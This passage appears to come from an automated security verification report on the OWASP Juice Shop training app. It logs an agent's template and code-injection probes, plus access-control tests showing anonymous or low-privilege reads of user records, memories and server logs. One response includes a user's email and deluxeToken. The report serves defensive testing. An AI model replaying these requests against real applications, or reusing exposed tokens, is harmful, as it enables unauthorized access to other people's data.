its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "d713936e1c9195dd5c2956c943e4cc5f" → "0514b0eb47148877177245456e94374b"; /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:40.803Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348+7586⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"0514b0eb47148877177245456e94374b","paymentDue":"2026-12-30T06:36:40.803Z"}
```

**Attack · step 32** (true condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "d713936e1c9195dd5c2956c943e4cc5f" → "f782202e8fdd1bc485ff939a6766790b"; /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:41.003Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348*7587⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"f782202e8fdd1bc485ff939a6766790b","paymentDue":"2026-12-30T06:36:41.003Z"}
```

**Attack · step 33** (false condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 24: same status 200; 2 of 3 JSON values differ, e.g. /orderNo: "d713936e1c9195dd5c2956c943e4cc5f" → "f782202e8fdd1bc485ff939a6766790b"; /paymentDue: "2026-12-30T06:36:39.403Z" → "2026-12-30T06:36:41.203Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦8348+7587⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"f782202e8fdd1bc485ff939a6766790b","paymentDue":"2026-12-30T06:36:41.203Z"}
```

**Step 6** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1${⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"7ef32e6c695a29b0d28b1340e2b0ed9f","paymentDue":"2026-12-30T06:36:25.742Z"}
```

**Step 7** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1$⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"7ef32e6c695a29b0d28b1340e2b0ed9f","paymentDue":"2026-12-30T06:36:25.942Z"}
```

**Step 8** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1{{⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"bb5501fb86a154ee63a209db7129faf5","paymentDue":"2026-12-30T06:36:26.142Z"}
```

**Step 9** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1{"}⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"bb5501fb86a154ee63a209db7129faf5","paymentDue":"2026-12-30T06:36:26.342Z"}
```

**Step 10** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1<%⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"bb5501fb86a154ee63a209db7129faf5","paymentDue":"2026-12-30T06:36:26.543Z"}
```

**Step 11** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1<⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"bb5501fb86a154ee63a209db7129faf5","paymentDue":"2026-12-30T06:36:26.742Z"}
```

**Step 12** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1#{⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"bb5501fb86a154ee63a209db7129faf5","paymentDue":"2026-12-30T06:36:26.942Z"}
```

**Step 13** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1#⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"b7c2de5ee0b7c9b138d166d21930823b","paymentDue":"2026-12-30T06:36:27.142Z"}
```

**Step 14** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1${⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"b7c2de5ee0b7c9b138d166d21930823b","paymentDue":"2026-12-30T06:36:27.342Z"}
```

**Step 15** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1$⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"b7c2de5ee0b7c9b138d166d21930823b","paymentDue":"2026-12-30T06:36:27.543Z"}
```

**Step 16** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1{{⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"b7c2de5ee0b7c9b138d166d21930823b","paymentDue":"2026-12-30T06:36:27.743Z"}
```

**Step 17** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1{"}⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"b7c2de5ee0b7c9b138d166d21930823b","paymentDue":"2026-12-30T06:36:27.943Z"}
```

**Step 18** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1<%⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"a277ccbf432ac872be679897e1456e0e","paymentDue":"2026-12-30T06:36:28.143Z"}
```

**Step 19** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1<⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"a277ccbf432ac872be679897e1456e0e","paymentDue":"2026-12-30T06:36:28.342Z"}
```

**Step 20** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1#{⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"a277ccbf432ac872be679897e1456e0e","paymentDue":"2026-12-30T06:36:28.542Z"}
```

**Step 21** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
engine error: no
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrff205df00","orderLinesData":"⟦1+1#⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff205df00","orderNo":"a277ccbf432ac872be679897e1456e0e","paymentDue":"2026-12-30T06:36:28.743Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 26 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 200 · 200, 106 B

the agent said: "orderLinesData is evaluated as a JS expression by notevil; a harmless arithmetic expression's result should be returned/reflected if code evaluation occurs, proving CWE-94."

experiment check: fresh arithmetic results were not returned in the controls' answers
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-029-5f4b465d6e54a69e-poc.har`

### Access control

<a id="t-041"></a>
#### 🟥 T-041 · Unauthenticated memories endpoint exposes user records — routes/memory.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-200 · access control | clear | 2026-12-16 06:46 UTC | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**What the test showed:** Exposure of sensitive information, because without a login, GET /rest/memories returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 500 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-041; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/memories` | account-1 | 200, 6183 bytes |
| **3** | `GET /rest/memories` | anonymous | 200, 6183 bytes |
| **4** | `GET /rest/vrffc19b3bff7b530e7` | anonymous | 500, 2450 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-259e427e5d8af611-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An anonymous caller with no credentials sent GET /rest/memories and received the same 200 response (length 6183) as a signed-in account-1 user, exposing the joined User object's email and deluxeToken fields for each memory; a random neighboring path without credentials returned a 500 error, confirming this is a real unauthenticated data exposure and not a generic unauthenticated success.
```

**Normal request · step 2** · `GET /rest/memories` as account-1 → 200, 6183 bytes

```text
Test agent: Signed-in account-1 requests the memories endpoint
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/memories` as anonymous → 200, 6183 bytes

```text
Test agent: Same request sent with no credentials returns identical 200 body including joined User record
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":13,"id":1,"caption":"😼 #zatschi #whoneedsfourlegs","imagePath":"assets/public/images/uploads/ᓚᘏᗢ-#zatschi-#whoneedsfourlegs-1572600969477.jpg","createdAt":"2026-12-16T05:48:56.348Z","updatedAt":"2026-12-16T05:48:56.348Z","User":{"id":13,"username":"","email":"bjoern@owasp.org","password":"[credential withheld]","role":"deluxe","deluxeToken":"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4","lastLoginIp":"","profileImage":"assets/public/images/uploads/13.jpg","totpSecret":"","isActive":true,"createdAt":"2026-12-16T05:48:55.560Z","updatedAt"
```

**Control · step 4** · `GET /rest/vrffc19b3bff7b530e7` as anonymous → 500, 2450 bytes

```text
Test agent: Same unauthenticated client requests a random neighboring path and gets a 500 error, not the same success
```

```http
GET /rest/vrffc19b3bff7b530e7 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 500.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories
Responses  crafted 200, 6183 B · 500, 2450 B

the agent said: "Anonymous caller can access /rest/memories and get identical response as signed-in account, exposing user records without authentication"
```

</details>

Cross-run key `routes/memory.ts|CWE-200` · files: `evidence/T-041-259e427e5d8af611-exchanges.json`, `evidence/T-041-259e427e5d8af611-poc.har` · [test details](#details-t-041)

<a id="t-053"></a>
#### 🟥 T-053 · User list readable by any authenticated user — server.ts:393

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-285 · access control | clear | 2026-12-16 06:49 UTC | [F-053](../assessment/appsec-assessment-juice-shop-standard.html#t-053) |

**What the test showed:** Improper authorization, because account-1 gets the same answer from GET /api/Users as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 4).
- ✓ **Control:** without login: 401 (step 3), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-053; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /api/Users` | admin-1 | 200, 6922 bytes |
| **3** | `GET /api/Users` | anonymous | 401, 972 bytes |
| **4** | `GET /api/Users` | account-1 | 200, 6922 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-053-7f4079ba562ff298-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: A normal customer account (account-1) sent GET /api/Users and received the identical full user listing (same body hash) that admin-1 receives, including other users' emails and roles, while the same request without any credentials was rejected with 401. This shows the endpoint only checks for authentication, not role, exposing all user records to any logged-in customer.
```

**Normal request · step 2** · `GET /api/Users` as admin-1 → 200, 6922 bytes

```text
Test agent: Admin reads the user list
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"id":1,"username":"","email":"admin@juice-sh.op","role":"admin","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png","isActive":true,"createdAt":"2026-12-16T05:48:55.558Z","updatedAt":"2026-12-16T05:48:55.558Z","deletedAt":null},{"id":2,"username":"vrf3b145577","email":"jim@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-16T05:48:55.558Z","updatedAt":"2026-12-16T06:33:37.468Z","deletedAt":null},{"id":3,"username
```

**Control · step 3** · `GET /api/Users` as anonymous → 401, 972 bytes

```text
Test agent: Same request without credentials is rejected
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

<html>
  <head>
    <meta charset='utf-8'> 
    <title>UnauthorizedError: No Authorization header was found</title>
```

**Attack · step 4** · `GET /api/Users` as account-1 → 200, 6922 bytes

```text
Test agent: Normal customer account gets the identical admin listing
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"id":1,"username":"","email":"admin@juice-sh.op","role":"admin","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png","isActive":true,"createdAt":"2026-12-16T05:48:55.558Z","updatedAt":"2026-12-16T05:48:55.558Z","deletedAt":null},{"id":2,"username":"vrf3b145577","email":"jim@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-16T05:48:55.558Z","updatedAt":"2026-12-16T06:33:37.468Z","deletedAt":null},{"id":3,"username
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users

the agent said: "GET /api/Users should only be accessible to admin; a normal customer token should not get the identical privileged listing."
```

</details>

Cross-run key `server.ts|CWE-285` · files: `evidence/T-053-7f4079ba562ff298-exchanges.json`, `evidence/T-053-7f4079ba562ff298-poc.har` · [test details](#details-t-053)

<a id="t-055"></a>
#### 🟥 T-055 · Any authenticated user can read other users' records — server.ts:395 · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-16 06:50 UTC | [F-055](../assessment/appsec-assessment-juice-shop-standard.html#t-055) |

**What the test showed:** Insecure direct object reference, because account-2 reads the record that account-1 already had.

- ✓ **Access shown:** account-2 got the answer of step 5, identical as compared in code (step 9).
- ✓ **Control:** without login: 401 (step 8), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-055; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a record account-1 already had; nothing was created.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Users` | account-1 | 200, 6922 bytes |
| 3 | `GET /api/Users` | account-2 | 200, 6922 bytes |
| **5** | `GET /api/Users/2` | account-1 | 200, 308 bytes |
| 6 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| 7 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **8** | `GET /api/Users/2` | anonymous | 401, 972 bytes |
| **9** | `GET /api/Users/2` | account-2 | 200, 308 bytes |
| **10** | `GET /api/Users/3` | account-2 | 200, 300 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-055-2be3da67e65eca0f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 8, which is not an exact quote from its recorded answer; the excerpt of step 9, which is not an exact quote from its recorded answer; the excerpt of step 10, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 9; mark 2, which is not in the answer shown of step 8.

```text
Test agent's account: An authenticated user (account-2) sent GET /api/Users/2 and received account-1's full record (email jim@juice-sh.op, role, profile image, timestamps) despite not owning it, identical to what account-1 itself gets. The same request without any credentials was rejected (401), and account-2's own record (id 3) differs, proving the endpoint has no ownership check beyond authentication.
```

**Normal request · step 5** · `GET /api/Users/2` as account-1 → 200, 308 bytes

```text
Test agent: Owner (account-1) reads its own user record
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 8** · `GET /api/Users/2` as anonymous → 401, 972 bytes

```text
Test agent: Same request with no credentials is rejected
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Attack · step 9** · `GET /api/Users/2` as account-2 → 200, 308 bytes

```text
Test agent: Different authenticated user (account-2) requests account-1's record and gets the identical data
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Outcome · step 10** · `GET /api/Users/3` as account-2 → 200, 300 bytes

```text
Test agent: account-2's own record differs, confirming step 9 exposed someone else's data
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 8 HTTP responses.
- **Result** — Another account got the owner's identical answer for a record that names the owner's user name.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users/:id

the agent said: "Any authenticated user can read another user's record via GET /api/Users/:id, not just their own."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-055-2be3da67e65eca0f-exchanges.json`, `evidence/T-055-2be3da67e65eca0f-poc.har` · [test details](#details-t-055)

#### ▫ T-055 · Any authenticated user can read other users' records — server.ts:395 · variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-639 · access control | [F-055](../assessment/appsec-assessment-juice-shop-standard.html#t-055) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `server.ts|CWE-639`

<a id="t-058"></a>
#### 🟥 T-058 · Server log files served without authentication or role — server.ts:306

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-16 06:55 UTC | [F-058](../assessment/appsec-assessment-juice-shop-standard.html#t-058) |

**What the test showed:** Missing authorization, because without a login, GET /support/logs/access.log.2026-12-16 returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 12, identical as compared in code (step 13).
- ✓ **Control:** random path next to it, without login: 404 (step 14), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-058; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /support/logs/` | anonymous | 200, 8882 bytes |
| 5 | `GET /support/logs/access.log.2026-12-16` | anonymous | 200, 23790 bytes |
| 8 | `GET /support/logs/access.log.2026-12-16` | admin-1 | 200, 23790 bytes |
| 9 | `GET /support/logs/access.log.2026-12-16` | account-1 | 200, 23790 bytes |
| **12** | `GET /support/logs/access.log.2026-12-16` | account-1 | 200, 23790 bytes |
| **13** | `GET /support/logs/access.log.2026-12-16` | anonymous | 200, 23790 bytes |
| **14** | `GET /support/logs/vrf2268aee77bb2dabc` | anonymous | 404, 1054 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-058-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 12, whose answer is withheld or not kept; the excerpt of step 13, whose answer is withheld or not kept; the excerpt of step 14, whose answer is withheld or not kept.

```text
Test agent's account: An attacker without any credentials can download server access log files (e.g. /support/logs/access.log.2026-12-16) that normally only an operator should see. The same request succeeded identically whether sent as a signed-in account or with no credentials at all, while a nearby non-existent path correctly returned 404, showing the log route itself has no access control.
```

**Normal request · step 12** · `GET /support/logs/access.log.2026-12-16` as account-1 → 200, 23790 bytes

```text
Test agent: Signed-in account requests the log file
```

```http
GET /support/logs/access.log.2026-12-16 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 13** · `GET /support/logs/access.log.2026-12-16` as anonymous → 200, 23790 bytes

```text
Test agent: Same log file requested with no credentials at all
```

```http
GET /support/logs/access.log.2026-12-16 HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 14** · `GET /support/logs/vrf2268aee77bb2dabc` as anonymous → 404, 1054 bytes

```text
Test agent: Nearby random path with no credentials, as a control
```

```http
GET /support/logs/vrf2268aee77bb2dabc HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/support/logs/access.log.2026-12-16` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 404.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /support/logs/access.log.2026-12-16
Responses  crafted 200, 23790 B · 404, 1054 B

the agent said: "The log file route requires no authentication: a signed-in account's request is answered identically without any credentials, unlike a random nearby path."
verdict not accepted: declare an access-control plan using an operator-supplied test resource
verdict not accepted: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-058-exchanges.json`, `evidence/T-058-poc.har` · [test details](#details-t-058)

<a id="t-044"></a>
#### 🟧 T-044 · Basket read without ownership check — routes/basket.ts:19

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟧 **Undecided · supporting evidence**, low confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-16 06:48 UTC | [F-044](../assessment/appsec-assessment-juice-shop-standard.html#t-044) |

**Observed (steps 4, 5, 6, 8)** Two accounts received the same record. Anonymous access was refused and the second account received different content for another record.

**Missing evidence** The test did not establish that the first record was private to one account.

**Alternative explanation** Both accounts may be entitled to read it.

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **4** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **5** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/basket/2` | account-2 | 200, 793 bytes |
| **8** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| 10 | `GET /rest/basket` | account-1 | 500, 2425 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-044-1a71a910d9624677-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (owner reads its record) · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-16T05:48:55.953Z"
```

**Normal request · step 8** (another account reads its own record) · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-16T05:48:55.953Z"
```

**Attack · step 6** (another account reads the owner's record) · `GET /rest/basket/2` as account-2 → 200, 793 bytes

```text
Compared with the normal request in step 4: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-16T05:48:55.953Z"
```

**Control · step 5** (without login) · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: No Authorization header was found OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
